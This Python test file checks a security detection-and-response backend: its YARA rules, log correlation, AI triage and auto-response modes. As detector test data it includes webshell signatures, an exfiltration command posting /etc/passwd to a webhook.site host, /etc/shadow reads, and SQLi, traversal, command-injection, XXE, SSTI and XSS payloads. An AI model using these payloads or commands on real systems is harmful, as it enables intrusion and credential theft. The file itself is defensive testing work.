"""AiDR: YARA engine, event ingestion/correlation, AI triage fallback, actions."""
from __future__ import annotations

import json
import sys
import time
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

_ROOT = Path(__file__).resolve().parents[2]
for _p in (_ROOT, _ROOT / "backend"):
    if str(_p) not in sys.path:
        sys.path.insert(0, str(_p))

from avds_agent import spec as av_spec  # noqa: E402
from app.aidr import service, yara_engine  # noqa: E402
from app.aidr.models import (  # noqa: E402
    AiDRFirewallSnapshot, AiDRReview, ResponseAction, SecurityEvent, YaraRule,
)
from app.database import SessionLocal  # noqa: E402
from app.main import app  # noqa: E402
from app.models.models import Incident  # noqa: E402

client = TestClient(app)
ADMIN = {"X-Role": "admin", "X-User": "alice"}
OPERATOR = {"X-Role": "operator", "X-User": "bob"}
VIEWER = {"X-Role": "viewer", "X-User": "carol"}


@pytest.fixture(autouse=True)
def clean_aidr():
    db = SessionLocal()
    try:
        for model in (SecurityEvent, AiDRReview, ResponseAction, AiDRFirewallSnapshot, YaraRule):
            db.query(model).delete()
        for inc in db.query(Incident).filter(Incident.source == "aidr").all():
            db.delete(inc)
        db.commit()
    finally:
        db.close()
    yield
    db = SessionLocal()
    try:
        for model in (SecurityEvent, AiDRReview, ResponseAction, AiDRFirewallSnapshot, YaraRule):
            db.query(model).delete()
        for inc in db.query(Incident).filter(Incident.source == "aidr").all():
            db.delete(inc)
        db.commit()
    finally:
        db.close()


def test_yara_subset_engine_and_validation():
    src = r'''
rule TEST_Webshell : webshell {
  meta:
    severity = "high"
  strings:
    $a = "eval($_POST" nocase
    $b = { 4D 5A ?? 00 }
    $c = /base64_decode\s*\(/i
  condition:
    any of them
}'''
    ok, names, errors = yara_engine.validate_source(src)
    assert ok and names == ["TEST_Webshell"] and errors == []
    rules = yara_engine.compile_source(src)
    assert [m["rule"] for m in yara_engine.scan_bytes(rules, b"<?php EVAL($_POST['x']); ?>")] == ["TEST_Webshell"]
    assert [m["rule"] for m in yara_engine.scan_bytes(rules, b"MZ\x00\x00")] == ["TEST_Webshell"]
    bad = yara_engine.validate_source('rule bad { strings: $a = "x" condition: $a and }')
    assert not bad[0] and bad[2]


def test_yara_api_and_builtin_seed():
    db = SessionLocal()
    try:
        assert service.seed_builtin_yara(db) >= 5
    finally:
        db.close()
    rules = client.get("/api/aidr/yara", headers=VIEWER).json()["rules"]
    assert len(rules) >= 5 and all(r["builtin"] for r in rules)
    created = client.post("/api/aidr/yara", headers=OPERATOR, json={
        "name": "TEST_Custom", "severity": "high",
        "source": 'rule TEST_Custom { strings: $a = "evil_marker" condition: $a }',
        "description": "test rule", "tags": ["test"],
    })
    assert created.status_code == 201, created.text
    rid = created.json()["id"]
    bad = client.post("/api/aidr/yara", headers=OPERATOR, json={
        "name": "TEST_Bad", "source": "not valid yara"})
    assert bad.status_code == 422
    test = client.post("/api/aidr/yara/test", headers=VIEWER, json={
        "source": 'rule R { strings: $a = "needle" condition: $a }', "sample": "a needle here"})
    assert test.status_code == 200 and test.json()["matches"][0]["rule"] == "R"
    toggle = client.patch(f"/api/aidr/yara/{rid}", headers=OPERATOR, json={"enabled": False})
    assert toggle.json()["enabled"] is False
    assert client.delete(f"/api/aidr/yara/{rid}", headers=OPERATOR).status_code == 403
    assert client.delete(f"/api/aidr/yara/{rid}", headers=ADMIN).status_code == 200


def test_event_ingest_correlation_and_ai_triage():
    now = time.time()
    events = [{"ts": now - 2 + i * 0.1, "source": "console", "category": "auth",
               "action": "console_login_failed", "outcome": "failure", "severity": "medium",
               "username": "root", "src_ip": "203.0.113.77",
               "message": "Failed password for root from 203.0.113.77"} for i in range(6)]
    res = client.post("/api/aidr/events/ingest", headers=OPERATOR, json={"events": events})
    assert res.status_code == 201, res.text
    assert res.json()["stored"] == 6
    assert res.json()["incidents_created"] == 1
    # duplicate upload is deduplicated
    dup = client.post("/api/aidr/events/ingest", headers=OPERATOR, json={"events": events}).json()
    assert dup["stored"] == 0
    ev = client.get("/api/aidr/events?severity=medium&q=203.0.113.77", headers=VIEWER).json()
    assert ev["total"] == 6 and ev["items"][0]["action"] == "console_login_failed"
    ov = client.get("/api/aidr/overview", headers=VIEWER).json()
    assert ov["counts"]["events_24h"] >= 6
    incs = [i for i in client.get("/api/incidents", headers=VIEWER).json() if i["source"] == "aidr"]
    assert len(incs) == 1
    iid = incs[0]["id"]
    assert "brute force" in incs[0]["title"].lower()
    review = client.post(f"/api/aidr/incidents/{iid}/review", headers=OPERATOR, json={})
    assert review.status_code == 200, review.text
    body = review.json()
    assert body["review"]["model"] == "fallback"
    assert body["review"]["severity"] in ("critical", "high", "medium")
    actions = body["created_actions"]
    assert any(a["action_type"] == "block_ip" and a["target"] == "203.0.113.77" for a in actions)
    detail = client.get(f"/api/incidents/{iid}", headers=VIEWER).json()
    assert detail["ai_status"] == "reviewed"
    assert len(detail["ai_events"]) == 6 and len(detail["reviews"]) >= 1
    act = actions[0]
    rejected = client.post(f"/api/aidr/actions/{act['id']}/reject", headers=OPERATOR)
    assert rejected.status_code == 200 and rejected.json()["status"] == "rejected"


def test_response_action_validation_and_spec():
    assert av_spec.compare_versions(av_spec.AGENT_VERSION, "1.1.0") >= 0
    assert av_spec.job_module("COLLECT_SECURITY_EVENTS") == "aidr.edr"
    assert av_spec.job_module("RESPONSE_ACTION") == "aidr.response"
    assert av_spec.job_module("FIREWALL_LIST") == "aidr.firewall"
    clean = av_spec.validate_job_params("RESPONSE_ACTION", {
        "action": "firewall_block", "target": "block ssh", "direction": "inbound",
        "protocol": "tcp", "port": "22", "remote": "203.0.113.0/24"})
    assert clean["remote"] == "203.0.113.0/24"
    with pytest.raises(ValueError):
        av_spec.validate_job_params("RESPONSE_ACTION", {"action": "block_ip", "target": "not-an-ip"})
    with pytest.raises(ValueError):
        av_spec.validate_job_params("RESPONSE_ACTION", {"action": "rm_rf", "target": "x"})
    # Action creation requires a linked agent; no agent in test DB -> 409
    r = client.post("/api/aidr/actions", headers=OPERATOR, json={
        "action_type": "block_ip", "target": "203.0.113.9", "agent_id": "agt_missing"})
    assert r.status_code == 409
    # viewer cannot create actions / ingest events
    assert client.post("/api/aidr/actions", headers=VIEWER, json={
        "action_type": "block_ip", "target": "203.0.113.9"}).status_code == 403
    assert client.get("/api/aidr/firewall", headers=VIEWER).status_code == 200
    assert client.get("/api/aidr/settings", headers=VIEWER).status_code == 200


def test_agent_clock_skew_auto_recovery(tmp_path):
    from avds_agent import crypto as av_crypto
    from avds_agent.core import AVDSAgent
    from avds_agent.platforms import SimulatedPlatform

    calls = []
    server_now = time.time() + 36000.0  # local clock is 10 hours behind

    def transport(method, path, body=b"", headers=None):
        calls.append((method, path, dict(headers or {})))
        if path == "/api/avds/agent/time":
            return 200, {}, json.dumps({"server_time": server_now}).encode()
        if path.startswith("/api/avds/agent/"):
            if len([c for c in calls if c[1] == path]) == 1:
                return 401, {}, json.dumps({"detail": "timestamp_skew"}).encode()
            ts = float((headers or {}).get("X-AVDS-Timestamp", "0"))
            assert abs(ts - server_now) < 5, "retry must use corrected server time"
            return 200, {}, json.dumps({"ok": True, "server_time": server_now}).encode()
        return 404, {}, b"{}"

    agent = AVDSAgent(tmp_path / "state", SimulatedPlatform(hostname="clock-test"),
                      transport=transport, agent_version="1.1.1")
    key = av_crypto.generate_private_key()
    agent.store.write_json("identity.json", {
        "agent_id": "agt_clocktest", "private_key_pem": av_crypto.private_key_to_pem(key).decode("ascii"),
        "public_key": av_crypto.private_public_b64(key),
    })
    status, _h, content = agent._signed_request("GET", "/api/avds/agent/policy")
    assert status == 200 and json.loads(content.decode())["ok"] is True
    assert any(c[1] == "/api/avds/agent/time" for c in calls)
    assert abs(agent._server_time_offset - 36000.0) < 10
    persisted = agent.store.read_json("clock_offset.json", {})
    assert abs(float(persisted.get("offset_seconds", 0)) - 36000.0) < 10


def _restore_settings(original):
    client.patch("/api/aidr/settings", headers=ADMIN, json={
        "mode": original.get("mode", "moderate"),
        "auto_review": original.get("auto_review", True),
        "auto_response": original.get("auto_response", "propose"),
        "custom_actions": original.get("custom_actions", ["block_ip", "quarantine_file"]),
        "custom_min_severity": original.get("custom_min_severity", "high"),
        "yara_scan_interval_seconds": original.get("yara_scan_interval_seconds", 43200),
        "collect_interval_seconds": original.get("collect_interval_seconds", 60),
        "retention_days": original.get("retention_days", 30),
    })


def test_readiness_endpoint_reports_integrations_and_layers():
    res = client.get("/api/aidr/readiness", headers=VIEWER)
    assert res.status_code == 200, res.text
    d = res.json()
    assert d["overall"]["total"] == len(d["integrations"]) == 12
    assert {"detect", "triage", "respond", "verify"} <= set(d["overall"]["layers"])
    ids = {i["id"] for i in d["integrations"]}
    assert {"avds_linux", "avds_windows", "firewall", "response", "yara",
            "correlation", "ai_triage", "threat_intel", "console_audit",
            "cloud_identity", "web_access_logs", "dlp_egress"} <= ids
    assert all(0 <= i["score"] <= 100 for i in d["integrations"])
    assert all(set(i["capabilities"]) == {"detect", "triage", "respond", "verify"}
               for i in d["integrations"])
    assert d["mode"]["id"] in ("low", "moderate", "high", "custom")
    assert client.get("/api/aidr/readiness", headers={"X-Role": "bogus"}).status_code in (200, 401, 403)


def test_enforcement_modes_policy_and_high_alert_execution(monkeypatch):
    original = client.get("/api/aidr/settings", headers=ADMIN).json()
    created: list = []
    try:
        high = client.patch("/api/aidr/settings", headers=ADMIN, json={"mode": "high"})
        assert high.status_code == 200, high.text
        body = high.json()
        assert body["mode"] == "high" and body["high_alert"] is True
        assert body["auto_review"] is True and body["auto_response"] == "auto_block"
        assert set(body["auto_approve_actions"]) >= {
            "block_ip", "kill_process", "quarantine_file", "isolate_host"}
        assert body["auto_approve_min_severity"] == "low"

        db = SessionLocal()
        try:
            allowed, min_sev = service._auto_approve_policy(db)
            assert allowed == {"block_ip", "kill_process", "quarantine_file", "isolate_host"}
            assert min_sev == "low"
        finally:
            db.close()

        # High-alert executes AI proposals without approval (including isolate_host)
        approved: list = []
        def fake_approve(db, actor, action_id):
            row = db.get(ResponseAction, int(action_id))
            row.status = "queued"
            row.approved_by = actor
            row.job_id = f"job_test_{action_id}"
            db.commit()
            approved.append((action_id, actor))
            return row
        monkeypatch.setattr(service, "approve_response_action", fake_approve)
        db = SessionLocal()
        try:
            row = ResponseAction(action_type="isolate_host", target="host", agent_id="agt_test",
                                 status="pending_approval", mode="ai", reversible=1,
                                 created_at=time.time())
            db.add(row)
            db.commit()
            db.refresh(row)
            created.append(row.id)
            service._auto_approve_if_enabled(db, row, "low", actor="aidr")
            db.refresh(row)
            assert row.status == "queued" and row.mode == "auto"
            assert approved and approved[-1][0] == row.id
        finally:
            db.close()

        # Low mode never auto-approves anything
        low = client.patch("/api/aidr/settings", headers=ADMIN, json={"mode": "low"}).json()
        assert low["mode"] == "low" and low["auto_approve_enabled"] is False
        assert low["auto_review"] is False and low["auto_response"] == "propose"
        db = SessionLocal()
        try:
            row2 = ResponseAction(action_type="block_ip", target="203.0.113.50",
                                  agent_id="agt_test", status="pending_approval",
                                  mode="ai", reversible=1, created_at=time.time())
            db.add(row2)
            db.commit()
            db.refresh(row2)
            created.append(row2.id)
            service._auto_approve_if_enabled(db, row2, "critical", actor="aidr")
            db.refresh(row2)
            assert row2.status == "pending_approval"
        finally:
            db.close()

        custom = client.patch("/api/aidr/settings", headers=ADMIN, json={
            "mode": "custom", "auto_review": True, "auto_response": "auto_block",
            "custom_actions": ["block_ip", "quarantine_file"],
            "custom_min_severity": "critical"}).json()
        assert custom["mode"] == "custom" and custom["auto_approve_enabled"] is True
        assert custom["auto_approve_actions"] == ["block_ip", "quarantine_file"]
        assert custom["auto_approve_min_severity"] == "critical"

        assert client.patch("/api/aidr/settings", headers=ADMIN,
                            json={"mode": "god"}).status_code == 422
        assert client.patch("/api/aidr/settings", headers=ADMIN,
                            json={"custom_min_severity": "nope"}).status_code == 422
        # Granular edits without a mode switch into Custom automatically
        auto = client.patch("/api/aidr/settings", headers=ADMIN,
                            json={"auto_response": "propose"}).json()
        assert auto["mode"] == "custom" and auto["auto_approve_enabled"] is False
    finally:
        _restore_settings(original)
        db = SessionLocal()
        try:
            for rid in created:
                row = db.get(ResponseAction, rid)
                if row is not None:
                    db.delete(row)
            db.commit()
        finally:
            db.close()


def test_artex_detection_pack_rules_and_correlation():
    """ARTEX agentic-framework detection pack: YARA rules + behavioral rules."""
    db = SessionLocal()
    try:
        added = service.seed_builtin_yara(db)
        assert added >= 0
        rules = {r.name: r for r in db.query(YaraRule).filter(YaraRule.builtin == 1).all()}
        expected = {"AIDR_ARTEX_Agent_Strings", "AIDR_JSP_Webshell", "AIDR_ASPX_Webshell",
                    "AIDR_SQL_Log_Webshell", "AIDR_Secret_Harvester", "AIDR_WebRoot_Script_Drop"}
        assert expected <= set(rules)
        # All built-in rules validate and the ARTEX rule matches a known marker.
        for r in rules.values():
            ok, _names, errors = yara_engine.validate_source(r.source)
            assert ok, f"{r.name}: {errors}"
        res = service.test_yara_rule(rules["AIDR_ARTEX_Agent_Strings"].source,
                                     "GET / HTTP/1.1\nUser-Agent: artex-enrich/1.0\nartex-probe-12345.jsp")
        assert res["ok"] and any(m["rule"] == "AIDR_ARTEX_Agent_Strings" for m in res["matches"])
        # Re-seeding restores a missing built-in on an existing tenant.
        victim = db.query(YaraRule).filter(YaraRule.name == "AIDR_ARTEX_Agent_Strings").first()
        db.delete(victim)
        db.commit()
        assert service.seed_builtin_yara(db) == 1
    finally:
        db.close()

    now = time.time()

    def ingest(events):
        r = client.post("/api/aidr/events/ingest", headers=OPERATOR, json={"events": events})
        assert r.status_code == 201, r.text
        return r.json()

    def inc_titles():
        items = client.get("/api/incidents", headers=VIEWER).json()
        return [i for i in items if i.get("source") == "aidr"]

    # ARTEX default user agent + probe file marker
    ingest([{"ts": now, "source": "web", "category": "http", "action": "http_request",
             "src_ip": "203.0.113.10",
             "message": "GET /admin HTTP/1.1 User-Agent: artex-enrich/1.0"}])
    ingest([{"ts": now + 0.1, "source": "linux-journal", "category": "file",
             "file_path": "/var/www/html/artex-probe-12345.jsp",
             "message": "file created artex-probe-12345.jsp"}])
    # Password spraying across accounts
    ingest([{"ts": now + 1 + i * 0.2, "source": "linux-journal",
             "message": f"Failed password for user{i} from 203.0.113.20"} for i in range(6)])
    # Machine-speed web probing burst
    ingest([{"ts": now + 2 + i * 0.05, "source": "web", "category": "http",
             "action": "http_request", "src_ip": "203.0.113.30",
             "message": f"GET /path-{i} HTTP/1.1"} for i in range(16)])
    # Secret-file access burst
    ingest([{"ts": now + 3 + i * 0.2, "source": "linux-journal",
             "message": "cat /etc/shadow", "process": f"cat /etc/shadow {i}"} for i in range(3)])
    # Web server spawning shell, SQL general_log webshell, webhook egress, web-root drop
    ingest([{"ts": now + 4, "source": "linux-journal",
             "message": "httpd spawned /bin/sh -c id"}])
    ingest([{"ts": now + 4.2, "source": "windows-system", "category": "process",
             "message": "SET GLOBAL general_log_file='/var/www/html/shell.jsp'"}])
    ingest([{"ts": now + 4.4, "source": "linux-journal",
             "message": "curl -X POST https://abc123.webhook.site/exfil -d @/etc/passwd"}])
    ingest([{"ts": now + 4.6, "source": "linux-journal",
             "message": "python3 wrote /var/www/html/upload/shell.php"}])

    titles = " | ".join(i["title"] for i in inc_titles())
    assert "ARTEX default user agent" in titles
    assert "ARTEX probe file marker" in titles
    assert "Password spraying" in titles
    assert "Machine-speed web probing" in titles
    assert "Secret-file access burst" in titles
    assert "Web server process spawned" in titles
    assert "SQL general_log" in titles
    assert "webhook / OAST" in titles
    assert "Script file dropped in web root" in titles
    cats = {i["category"] for i in inc_titles()}
    assert {"artex", "auth", "web", "credential_access"} <= cats

    # Catalog exposes the new behavioral detections.
    catalog = {d["id"] for d in client.get("/api/aidr/detections", headers=VIEWER).json()["correlation"]}
    assert {"COR-SPRAY", "COR-WEB-BURST", "COR-ARTEX-MARKERS", "COR-WEBSHELL",
            "COR-WEBHOOK-OAST", "COR-SECRET-BURST"} <= catalog

    # YARA scan schedule is configurable.
    original = client.get("/api/aidr/settings", headers=ADMIN).json()
    try:
        patched = client.patch("/api/aidr/settings", headers=ADMIN,
                               json={"yara_scan_interval_seconds": 3600})
        assert patched.status_code == 200 and patched.json()["yara_scan_interval_seconds"] == 3600
        assert client.patch("/api/aidr/settings", headers=ADMIN,
                            json={"yara_scan_interval_seconds": 5}).status_code == 422
    finally:
        _restore_settings(original)


def test_rule_tagged_event_auto_creates_incident():
    """Any event tagged with a detection rule auto-creates an incident even at low severity."""
    now = time.time()
    res = client.post("/api/aidr/events/ingest", headers=OPERATOR, json={"events": [{
        "ts": now, "source": "custom-sensor", "category": "detection",
        "severity": "low", "rule_id": "DR-TEST-1", "rule_name": "TEST_Rule_Match",
        "message": "sensor reported a rule hit", "hostname": "sensor-host",
    }]})
    assert res.status_code == 201, res.text
    assert res.json()["incidents_created"] == 1
    incs = [i for i in client.get("/api/incidents", headers=VIEWER).json()
            if i.get("source") == "aidr" and "TEST_Rule_Match" in (i.get("title") or "")]
    assert incs and incs[0]["severity"] == "high"
    assert incs[0]["category"] == "detection"


def test_yara_match_counters_reconcile_with_events():
    db = SessionLocal()
    try:
        service.seed_builtin_yara(db)
        rule = db.query(YaraRule).filter(YaraRule.name == "AIDR_ARTEX_Agent_Strings").first()
        assert rule is not None
        rule.match_count = 7
        rule.last_matched_at = time.time()
        db.commit()
        # No live match events in this test fixture -> counters reset to zero.
        assert service.reconcile_yara_match_counts(db) >= 1
        db.refresh(rule)
        assert rule.match_count == 0 and rule.last_matched_at == 0
    finally:
        db.close()


def test_vulnerability_attempt_detection_rules():
    now = time.time()

    def ingest(events):
        r = client.post("/api/aidr/events/ingest", headers=OPERATOR, json={"events": events})
        assert r.status_code == 201, r.text
        return r.json()

    # Single-technique attempts auto-create incidents.
    samples = [
        ("203.0.113.61", "vuln_sqli_attempt", "GET /products?id=1' UNION SELECT username,password FROM users-- HTTP/1.1"),
        ("203.0.113.62", "vuln_path_traversal_attempt", "GET /download?file=../../../../etc/passwd HTTP/1.1"),
        ("203.0.113.63", "vuln_cmd_injection_attempt", "GET /ping?host=127.0.0.1; cat /etc/passwd HTTP/1.1"),
        ("203.0.113.64", "vuln_xxe_attempt", 'POST /xml <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'),
        ("203.0.113.65", "vuln_ssti_attempt", "GET /render?name={{7*7}} HTTP/1.1"),
        ("203.0.113.66", "vuln_upload_attempt", 'POST /upload multipart/form-data; filename="shell.jsp"'),
        ("203.0.113.67", "vuln_scanner_activity", "GET / HTTP/1.1 User-Agent: sqlmap/1.8"),
    ]
    for i, (ip, action, msg) in enumerate(samples):
        ingest([{"ts": now + i * 0.2, "source": "web", "category": "http",
                 "action": "http_request", "src_ip": ip, "hostname": "web01", "message": msg}])
        evs = client.get(f"/api/aidr/events?q={ip}", headers=VIEWER).json()["items"]
        assert evs and evs[0]["action"] == action, (ip, evs[:1])
        assert evs[0]["category"] == "vulnerability_attempt"

    titles = " | ".join(i["title"] for i in client.get("/api/incidents", headers=VIEWER).json()
                        if i.get("source") == "aidr")
    assert "SQL injection attempt" in titles
    assert "path traversal / LFI attempt" in titles
    assert "command injection attempt" in titles
    assert "XXE injection attempt" in titles
    assert "server-side template injection attempt" in titles
    assert "malicious file upload attempt" in titles
    assert "vulnerability scanner activity" in titles
    cats = {i["category"] for i in client.get("/api/incidents", headers=VIEWER).json()
            if i.get("source") == "aidr"}
    assert "vulnerability_attempt" in cats

    # Multiple techniques from one source escalate to a critical burst incident.
    burst_ip = "203.0.113.68"
    ingest([
        {"ts": now + 3, "source": "web", "category": "http", "src_ip": burst_ip,
         "hostname": "web01", "message": "GET /?id=1' OR '1'='1"},
        {"ts": now + 3.1, "source": "web", "category": "http", "src_ip": burst_ip,
         "hostname": "web01", "message": "GET /?file=../../../../etc/passwd"},
        {"ts": now + 3.2, "source": "web", "category": "http", "src_ip": burst_ip,
         "hostname": "web01", "message": "GET /ping?h=127.0.0.1; whoami"},
    ])
    burst = [i for i in client.get("/api/incidents", headers=VIEWER).json()
             if i.get("source") == "aidr" and "Vulnerability exploitation attempts" in i["title"]]
    assert burst and burst[0]["severity"] == "critical"

    # URL-encoded payloads from real web logs/proxies are still detected.
    encoded = [
        ("203.0.113.71", "vuln_sqli_attempt", "GET /products?id=1%27+OR+%271%27%3D%271 HTTP/1.1"),
        ("203.0.113.72", "vuln_xss_attempt", "GET /search?q=%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E HTTP/1.1"),
        ("203.0.113.73", "vuln_cmd_injection_attempt", "GET /ping?cmd=test%3B+cat+%2Fetc%2Fpasswd HTTP/1.1"),
        ("203.0.113.74", "vuln_ssti_attempt", "GET /profile?name=%7B%7B7%2A7%7D%7D HTTP/1.1"),
        ("203.0.113.75", "vuln_sqli_attempt", "GET /?id=1%2527%2520OR%2520%25271%2527%253D%25271 HTTP/1.1"),
        ("203.0.113.76", "vuln_xss_attempt", "GET /?q=%26lt%3Bscript%26gt%3Balert(1)%26lt%3B/script%26gt%3B HTTP/1.1"),
        ("203.0.113.77", "vuln_sqli_attempt", "GET /?id=1'/**/OR/**/'1'='1 HTTP/1.1"),
        ("203.0.113.78", "vuln_sqli_attempt", "GET /?sort=1/**/UNION/**/SELECT/**/username/**/FROM/**/users HTTP/1.1"),
        ("203.0.113.79", "vuln_xss_attempt", "GET /?q=%25253Cscript%25253Ealert(1)%25253C/script%25253E HTTP/1.1"),
    ]
    for i, (ip, action, msg) in enumerate(encoded):
        ingest([{"ts": now + 5 + i * 0.2, "source": "syslog", "category": "web",
                 "action": "http_request", "src_ip": ip, "hostname": "web01", "message": msg}])
        evs = client.get(f"/api/aidr/events?q={ip}", headers=VIEWER).json()["items"]
        assert evs and evs[0]["action"] == action, (ip, evs[:1])
        assert evs[0]["category"] == "vulnerability_attempt"

    # New rules are exposed in the correlation catalog.
    catalog = {d["id"] for d in client.get("/api/aidr/detections", headers=VIEWER).json()["correlation"]}
    assert {"COR-VULN-SQLI", "COR-VULN-XSS", "COR-VULN-TRAVERSAL", "COR-VULN-CMDI",
            "COR-VULN-XXE", "COR-VULN-SSTI", "COR-VULN-UPLOAD", "COR-VULN-SCANNER",
            "COR-VULN-BURST"} <= catalog
